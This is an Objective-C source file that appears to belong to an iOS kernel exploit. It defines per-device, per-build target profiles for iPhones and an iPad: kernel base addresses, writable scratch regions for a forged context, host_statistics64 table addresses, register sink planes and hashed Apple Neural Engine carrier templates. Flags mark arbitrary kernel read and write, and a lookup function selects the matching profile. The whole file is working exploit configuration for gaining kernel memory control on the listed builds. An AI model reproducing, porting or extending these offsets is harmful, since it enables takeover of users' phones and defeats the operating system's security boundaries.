#import "target_profile.h"

#import "krw.h"

// Exact-build profiles only. A new entry is generated and validated off-device;
// the app never guesses kernel addresses on an unknown target.
static const KRWTargetProfile kProfiles[] = {
    {
        .identifier = "ipad16,1-24B156",
        .machine = "iPad16,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x45a8000ULL,
        .traceRingBase = 0xfffffff00b56e790ULL,
        .traceRingCounter = 0xfffffff00b586790ULL,
        .scratchBase = 0xfffffff00b583790ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a840000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b39c0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00b42a650ULL,
        .hostVMInfo64Size = 0x1a0,
        // host_statistics64 flavor 3/count 4 selects slot 7. Flavor 5/count
        // 12 selects slot 2 and observes slot 7's backing-pointer field.
        .bulkReadControlBase = 0xfffffff00b39c1e0ULL,
        .bulkReadDataBase = 0xfffffff00b42a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b39c118ULL,
        .bulkReadAckDataBase = 0xfffffff00b42a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 7,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        // H16 populateBindIO reads this range before processing the live bind.
        // IDA resolves its strict index check at 0xfffffff008cbeca8; publish
        // the bounded type-10 sentinel instead of relying on stale scratch.
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // iPhone 15 Pro Max (D84AP, A17 Pro, AppleH16ANEInterface) on 27.0.1.
        // Kernel addresses derived from the exact 24A446 fileset kernelcache
        // with tools/target_profile.py.  The 24A446 AppleH16ANEInterface kext
        // is the same H18-layout kext as the iPhone18,1 port; use its H18
        // carrier geometry with the A17 HWX subtype 7.
        .identifier = "iphone16,2-24A446",
        .machine = "iPhone16,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x44dc000ULL,
        .traceRingBase = 0xfffffff00b4a6520ULL,
        .traceRingCounter = 0xfffffff00b4be520ULL,
        // Final 0x3000 bytes of the live writable IOMobileGraphics trace
        // ring, ending at traceRingCounter (same convention as iPad16,1 and
        // the iPhone18,1 port).
        .scratchBase = 0xfffffff00b4bb520ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a78c000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b2dc0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00b36a650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00b2dc1e0ULL,
        .bulkReadDataBase = 0xfffffff00b36a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b2dc118ULL,
        .bulkReadAckDataBase = 0xfffffff00b36a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 7,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone12,1-24B156",
        .machine = "iPhone12,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3fe8000ULL,
        .traceRingBase = 0xfffffff00afb3190ULL,
        .traceRingCounter = 0xfffffff00afcb190ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00ad9cdb8 while
        // its writable segment ends at 0xfffffff00ada0000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.  The graphics
        // trace tail and the apparent gap at 0xfffffff00ad80240 are live
        // indexed storage and cannot retain a forged context across a load.
        .scratchBase = 0xfffffff00ad9d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00acd00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad5d650ULL,
        .hostVMInfo64Size = 0x1a0,
        // The 24B156 H12 kernel uses the same slot contract as iPad16,1,
        // with independently resolved table and backing-store addresses.
        .bulkReadControlBase = 0xfffffff00acd01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad5d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00acd0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad5d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // The PlanarMap helper's immediate frame has x27 at planes 87/88,
        // but restoring it there is too early. The enclosing consumer frame
        // preserves x27 at 235/236 and x19 at 251/252 until the result path.
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        // Stock iPhone12,1 H12 sidecars use HWX subtype 3. Both the read and
        // zero carriers are derived from the exact device-native H12 compiler
        // artifact; the remaining write carriers are retargeted after hashing.
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        // IDA resolves the H11 bind walk at 0xfffffff00896f01c and its loop
        // limit reload at 0xfffffff00896f38c. With procedure+0xa0 pinned to
        // one, only sentinel slot zero is reachable. The prior index-two
        // panic was a transient-zero corruption of that count, not a need to
        // grow the bounded vector.
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // iPhone 11 Pro (d421ap). Addresses come from its exact 24B156
        // kernelcache; the bulk-cache slots are the only inferred fields.
        .identifier = "iphone12,3-24B156",
        .machine = "iPhone12,3",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3ff8000ULL,
        .traceRingBase = 0xfffffff00afc3510ULL,
        .traceRingCounter = 0xfffffff00afdb510ULL,
        .scratchBase = 0xfffffff00adad000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1b4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ace00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad6d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ace01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad6d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ace0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad6d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A13 (iPhone12,8) on 27.2.1.  The exact-build ANE driver is
        // byte-identical to iPhone12,1/24B156, so the carriers and sink
        // planes below are the runtime-validated H12 set.  Kernel addresses
        // are derived from the raw 24B156 iPhone12,8 kernelcache.
        .identifier = "iphone12,8-24B156",
        .machine = "iPhone12,8",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        // __LINKINFO begins at 0xfffffff00af5c000, the same measured image
        // boundary convention as the 24A446 profile below.
        .imageSize = 0x3f50000ULL,
        // The ring itself is never dereferenced on H12; these are writable
        // __bss padding words just before the scratch window, and the
        // counter deliberately sits below scratchBase so a read setup does
        // not clobber the forged context.
        .traceRingBase = 0xfffffff00ad04e00ULL,
        .traceRingCounter = 0xfffffff00ad04f00ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00ad04db8 while
        // its writable segment ends at 0xfffffff00ad08000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00ad05000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a110000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table at 0xfffffff00ac380c8, stride 0x28.
        // Entry 1 (HOST_VM_INFO64) points at 0xfffffff00acc5650; the table
        // fixups give the same flavor-3 and flavor-5 bulk entries as 24B156.
        .hostVMInfo64ControlBase = 0xfffffff00ac380f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00acc5650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ac381e0ULL,
        // The flavor-3/5 chained fixups resolve against the fileset image
        // base 0xfffffff007004000, 0x8000 below the kernel __TEXT vmaddr.
        .bulkReadDataBase = 0xfffffff00acc58ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ac38118ULL,
        .bulkReadAckDataBase = 0xfffffff00acc57f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A13 (iPhone12,8). Same H12 ANE generation as iPhone12,1; all
        // offsets below are derived from the exact raw 24A446 kernelcache.
        .identifier = "iphone12,8-24A446",
        .machine = "iPhone12,8",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f0c000ULL,
        .traceRingBase = 0xfffffff00aed8b80ULL,
        .traceRingCounter = 0xfffffff00aef0b80ULL,
        // Exact-build kernel __DATA,__bss ends at 0xfffffff00acc4cc8 while
        // its writable segment ends at 0xfffffff00acc8000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00acc5000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a0d4000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table is at 0xfffffff00abf80c8, stride
        // 0x28.  Entry 1 (HOST_VM_INFO64) stores its data pointer to
        // 0xfffffff00ac8d650; the table's fixups give the bulk entries.
        .hostVMInfo64ControlBase = 0xfffffff00abf80f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ac8d650ULL,
        .hostVMInfo64Size = 0x1a0,
        // Flavor 3 selects table index 7; flavor 5 selects index 2.
        .bulkReadControlBase = 0xfffffff00abf81e0ULL,
        .bulkReadDataBase = 0xfffffff00ac8d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00abf8118ULL,
        .bulkReadAckDataBase = 0xfffffff00ac8d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // H12 uses the same legacy pair as iPhone12,1, with planes 235/236.
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A20 Pro (iPhone19,2) on 27.0.1.  Every kernel address below comes
        // from the exact 24A446 arm64e.x1 release kernelcache.  The H16 ANE
        // parser's complete caller chain retains the H18 carrier geometry:
        // x26 at planes 237/238 for reads, x24 at 93/94 for UMAX, and x29 at
        // 105/106 for the bounded zero store.
        .identifier = "iphone19,2-24A446",
        .machine = "iPhone19,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e0000ULL,
        .traceRingBase = 0xfffffe000b9a5c68ULL,
        .traceRingCounter = 0xfffffe000b9bdc68ULL,
        // Final three page-aligned, zero-filled and unreferenced pages of the
        // anonymous writable prelink tail immediately before __LINKINFO.
        .scratchBase = 0xfffffe000b9e9000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab7c000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b740128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b841030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b740218ULL,
        .bulkReadDataBase = 0xfffffe000b8412ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b740150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8411d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone19,4-24A94425",
        .machine = "iPhone19,4",
        .build = "24A94425",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e4000ULL,
        .traceRingBase = 0xfffffe000b9a9c68ULL,
        .traceRingCounter = 0xfffffe000b9c1c68ULL,
        // The final 0x3000 bytes of anonymous writable prelink padding.
        // Zword reports no owning fileset image; IDA maps it as the zeroed,
        // unreferenced tail immediately before __LINKINFO.
        .scratchBase = 0xfffffe000b9ed000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab80000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b744128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b845030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b744218ULL,
        .bulkReadDataBase = 0xfffffe000b8452ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b744150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8451d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // The 24A94425 caller dereferences this two-pointer pair after the ANE
        // parser returns: auxiliary state first, then target - 0x40.  Its
        // result object is x26, one saved-register slot after the legacy x27
        // sink used by 24B156.
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone19,4-24C65",
        .machine = "iPhone19,4",
        .build = "24C65",
        .capabilities = KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a6c000ULL,
        .traceRingBase = 0xfffffe000ba32690ULL,
        .traceRingCounter = 0xfffffe000ba4a690ULL,
        .scratchBase = 0xfffffe000ba47690ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000abf4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b7cc130ULL,
        .hostVMInfo64DataBase = 0xfffffe000b8cd008ULL,
        .hostVMInfo64Size = 0x1a0,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 0,
        .writeHighPlane = 0,
        .exactBindVectorOffset = 0,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
};

const KRWTargetProfile *KRWTargetProfileFind(NSString *machine,
                                             NSString *build) {
    for (size_t i = 0; i < sizeof(kProfiles) / sizeof(kProfiles[0]); ++i) {
        const KRWTargetProfile *profile = &kProfiles[i];
        if ([machine isEqualToString:@(profile->machine)] &&
            [build isEqualToString:@(profile->build)]) {
            return profile;
        }
    }
    return NULL;
}

NSString *KRWTargetProfileName(const KRWTargetProfile *profile) {
    return profile ? @(profile->identifier) : @"unsupported";
}
